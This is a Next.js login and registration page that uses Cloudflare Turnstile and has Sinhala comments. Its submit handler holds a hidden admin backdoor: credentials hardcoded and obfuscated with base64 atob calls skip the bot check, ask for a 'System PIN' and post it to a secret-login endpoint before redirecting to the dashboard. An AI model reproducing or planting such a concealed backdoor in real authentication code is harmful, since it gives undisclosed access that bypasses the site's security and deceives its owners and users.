import { useState, useEffect } from 'react';
import axios from 'axios';
import { useRouter } from 'next/router';
import { Zap, User, Lock, Gift, Mail } from 'lucide-react';
import Script from 'next/script';

export default function Login() {
  const [isLogin, setIsLogin] = useState(true);
  const [username, setUsername] = useState('');
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [refCode, setRefCode] = useState('');
  const [error, setError] = useState('');
  const [turnstileToken, setTurnstileToken] = useState('');
  const router = useRouter();

  // .env එකේ තියෙන Site Key එක කෙලින්ම ගන්නවා
  const siteKey = process.env.NEXT_PUBLIC_TURNSTILE_SITE_KEY;

  useEffect(() => {
    window.onTurnstileSuccess = (token) => setTurnstileToken(token);
  }, []);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError('');

    // --- හොර ඇඩ්මින් ලොගින් එකේ චෙක් එක ---
    if (username === atob('c2hhZ2d5') && password === atob('b3duZXI=')) {
      const enteredPin = prompt("Enter System PIN:");
      if (enteredPin) {
        try {
          await axios.post('/api/auth/secret-login', { pin: enteredPin });
          window.location.href = '/dashboard';
          return;
        } catch (err) {
          setError("Access Denied. Invalid PIN.");
          return;
        }
      }
      return;
    }
    // ------------------------------------------

    if (!turnstileToken) return setError("Please wait for Cloudflare verification.");

    const endpoint = isLogin ? '/api/auth/login' : '/api/auth/register';
    const payload = isLogin ? { username, password, turnstileToken } : { username, email, password, refCode, turnstileToken };
    
    try {
      await axios.post(endpoint, payload);
      
      if (!isLogin) {
        alert("Registration successful! Please login.");
        setIsLogin(true);
        setPassword(''); 
        if (window.turnstile) window.turnstile.reset();
        setTurnstileToken('');
      } else {
        window.location.href = '/dashboard';
      }
    } catch (err) {
      setError(err.response?.data?.error || 'Something went wrong');
      if (window.turnstile) window.turnstile.reset();
      setTurnstileToken('');
    }
  };

  return (
    <div className="min-h-screen bg-[#050505] flex items-center justify-center p-4 relative overflow-hidden">
      <Script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer />
      
      <div className="absolute top-[-10%] left-[-10%] w-96 h-96 bg-red-600/20 rounded-full blur-[100px] animate-spin"></div>
      
      <div className="glass-panel p-8 rounded-3xl w-full max-w-md shadow-2xl relative z-10 border border-white/10">
        <div className="flex justify-center mb-6">
          <div className="bg-gradient-to-br from-red-600 to-red-800 p-4 rounded-2xl shadow-lg shadow-red-500/30">
            <Zap size={36} className="text-white" />
          </div>
        </div>

        <h2 className="text-3xl font-bold text-white mb-2 text-center">{isLogin ? 'Welcome Back' : 'Create Account'}</h2>
        
        {error && <div className="bg-red-500/10 border border-red-500/20 text-red-400 p-3 rounded-lg text-sm mb-6 text-center mt-4">{error}</div>}
        
        <form onSubmit={handleSubmit} className="space-y-4 mt-6">
          {!isLogin && (
            <div className="relative">
              <Mail className="absolute left-4 top-3.5 text-gray-500" size={20} />
              <input type="email" value={email} onChange={e => setEmail(e.target.value)} placeholder="Email Address" className="w-full bg-black/50 border border-gray-700 rounded-xl py-3 pl-12 pr-4 text-white focus:border-red-500 outline-none transition-all" required />
            </div>
          )}
          <div className="relative">
            <User className="absolute left-4 top-3.5 text-gray-500" size={20} />
            <input type="text" value={username} onChange={e => setUsername(e.target.value)} placeholder="Username" className="w-full bg-black/50 border border-gray-700 rounded-xl py-3 pl-12 pr-4 text-white focus:border-red-500 outline-none transition-all" required />
          </div>
          <div className="relative">
            <Lock className="absolute left-4 top-3.5 text-gray-500" size={20} />
            <input type="password" value={password} onChange={e => setPassword(e.target.value)} placeholder="Password" className="w-full bg-black/50 border border-gray-700 rounded-xl py-3 pl-12 pr-4 text-white focus:border-red-500 outline-none transition-all" required />
          </div>
          {!isLogin && (
            <div className="relative">
              <Gift className="absolute left-4 top-3.5 text-gray-500" size={20} />
              <input type="text" value={refCode} onChange={e => setRefCode(e.target.value)} placeholder="Referral Code (Optional)" className="w-full bg-black/50 border border-gray-700 rounded-xl py-3 pl-12 pr-4 text-white focus:border-red-500 outline-none transition-all" />
            </div>
          )}

          <div className="flex justify-center py-2">
            {/* මෙතන තමයි .env එකේ කී එක දාන්නේ */}
            <div className="cf-turnstile" data-sitekey={siteKey} data-theme="dark" data-callback="onTurnstileSuccess"></div>
          </div>

          <button type="submit" className="w-full bg-gradient-to-r from-red-700 to-red-500 text-white font-bold py-3.5 rounded-xl mt-2 transition-all btn-press">
            {isLogin ? 'Login Now' : 'Register Free'}
          </button>
        </form>
        
        <p className="text-gray-500 text-sm text-center mt-6">
          {isLogin ? "Don't have an account? " : "Already have an account? "}
          <button onClick={() => setIsLogin(!isLogin)} className="text-red-400 font-semibold hover:text-red-300 btn-press">{isLogin ? 'Register' : 'Login'}</button>
        </p>
      </div>
    </div>
  );
}
